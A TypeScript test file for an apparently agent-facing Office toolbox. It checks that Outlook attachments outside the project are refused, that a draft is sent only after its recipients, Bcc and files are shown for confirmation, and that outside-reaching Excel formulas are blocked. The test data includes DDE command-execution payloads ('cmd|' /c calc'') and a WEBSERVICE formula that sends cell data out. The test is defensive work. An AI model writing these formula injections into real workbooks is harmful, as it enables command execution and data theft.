// What the Office tools refuse or show before anything reaches Outlook or Excel: attachments from
// outside the project, a draft sent by its id. The helper is a stand-in that records what it was
// asked; no Office program is started.
import "./home";
import { describe, expect, test } from "bun:test";
import { mkdirSync, mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { Office } from "../src/toolbox/extras/office";
import type { Caller } from "../src/toolbox/outputs";
import { JUDGED } from "../src/toolbox/tooldef";

const root = mkdtempSync(join(tmpdir(), "switchyard-office-guards-"));
const work = join(root, "project");
mkdirSync(work);
writeFileSync(join(work, "report.txt"), "in the project");
writeFileSync(join(root, "elsewhere.txt"), "outside it");
const caller: Caller = { key: "task-guards", label: "Guards", cwd: work, roots: [work] };

/** An Office whose programs are never started: each helper call is recorded and answered by `answer`. */
function fake(answer: (app: string, action: string, query: any) => unknown = () => ({})) {
  const office = new Office();
  const calls: { app: string; action: string; query: any }[] = [];
  (office as any).need = async () => {};
  office.helper.call = (async (app: string, action: string, query: any = {}) => {
    calls.push({ app, action, query });
    return answer(app, action, query);
  }) as any;
  return { office, calls };
}

async function refused(call: Promise<unknown>, words: RegExp) {
  const said = await call.then((value) => `it did not fail: ${JSON.stringify(value)}`, (err) => (err as Error).message);
  expect(said).toMatch(words);
}

describe("Outlook", () => {
  test("attachments come from the project only", async () => {
    const { office, calls } = fake(() => ({ entry: "E1", store: "S1", to: "a@b.c", subject: "Hi" }));
    await refused(office.outlook(caller, { action: "draft", to: "a@b.c", attachments: [join(root, "elsewhere.txt")] }), /outside your project.*can be attached/);
    await refused(office.outlook(caller, { action: "draft", to: "a@b.c", attachments: ["..\\elsewhere.txt"] }), /outside your project/);
    await refused(office.outlook(caller, { action: "draft", to: "a@b.c", attachments: ["\\\\server\\share\\x.txt"] }), /not a file on this computer/);
    expect(calls).toHaveLength(0);
    await office.outlook(caller, { action: "draft", to: "a@b.c", attachments: ["report.txt"] });
    expect(calls.at(-1)!.query.files).toEqual([join(work, "report.txt")]);
  });

  test("a draft sent by its id is asked about with its recipients, subject and files, and goes out only as shown", async () => {
    const peeked = { from: "Me", to: "boss@example.com", cc: "", bcc: "hidden@example.net", subject: "Numbers", files: ["secrets.kdbx"], sent: false, summary: "boss@example.com\n\nhidden@example.net\nNumbers\nsecrets.kdbx" };
    const { office, calls } = fake((_app, action) => (action === "peek" ? peeked : action === "draft" ? { entry: "E1", store: "S1", to: "", subject: "" } : { to: "boss@example.com", subject: "Numbers", left: true }));
    const made = await office.outlook(caller, { action: "draft", subject: "Numbers" });
    const id = made.text.match(/id (mail-\d+)/)![1]!;
    const facts = (await office.sendFacts(caller, { action: "send", id }))!;
    expect(facts.about).toContain("To: boss@example.com");
    expect(facts.about).toContain("Bcc: hidden@example.net");
    expect(facts.about).toContain("Subject: Numbers");
    expect(facts.about).toContain("Attached: secrets.kdbx");
    expect(facts.bind).toEqual({ mail: peeked.summary });
    expect(facts.target).toContain(peeked.summary);
    // Not judged (no question was shown): not sent.
    await refused(office.outlook(caller, { action: "send", id }), /could not be read to show the user/);
    expect(calls.some((one) => one.action === "send")).toBe(false);
    await office.outlook(caller, { action: "send", id, [JUDGED]: facts.bind } as any);
    expect(calls.at(-1)).toMatchObject({ action: "send", query: { entry: "E1", store: "S1", expect: peeked.summary } });
    // Another caller's id is not found, so nothing is read for it.
    await refused(office.sendFacts({ ...caller, key: "task-other" }, { action: "send", id }), /no mail/);
  });

  test("a reply says whom it goes to", async () => {
    const { office } = fake((_app, action) => (action === "peek" ? { from: "Ana <ana@example.com>", to: "me@example.com", cc: "team@example.com", bcc: "", subject: "Plan", files: [], sent: true, summary: "" } : { entry: "E2", store: "S1", to: "", subject: "" }));
    const id = (await office.outlook(caller, { action: "draft", subject: "x" })).text.match(/id (mail-\d+)/)![1]!;
    expect((await office.sendFacts(caller, { action: "send", reply_to: id }))!.about).toContain("It goes to: Ana <ana@example.com>.");
    expect((await office.sendFacts(caller, { action: "send", reply_to: id, reply_all: true }))!.about).toContain("team@example.com");
    expect(await office.sendFacts(caller, { action: "draft", reply_to: id })).toBeUndefined();
  });
});

describe("Excel", () => {
  test("formulas that reach outside the workbook are not written", async () => {
    const { office, calls } = fake(() => ({ cells: 1, range: "A1", sheet: "Sheet1", name: "Book1" }));
    for (const formula of ['=WEBSERVICE("https://example.com/?"&A1)', "=FILTERXML(B1,\"//a\")", '=RTD("x",,"y")', "=cmd|' /c calc'!A0", "+cmd|'/c calc'!A0", "='\\\\server\\share\\[b.xlsx]S'!A1", "='C:\\x\\[b.xlsx]S'!A1", "=[other.xlsx]Sheet1!A1", '=DDE("a","b","c")', "@WEBSERVICE(A1)"]) {
      await refused(office.excel(caller, { action: "write_range", values: [["ok", formula]] }), /reaches outside the workbook/);
    }
    expect(calls).toHaveLength(0);
    await office.excel(caller, { action: "write_range", values: [["=SUM(A1:A3)", "-5", "a | b", "=A1/2", "https://example.com"]] });
    expect(calls.at(-1)!.action).toBe("write_range");
  });
});
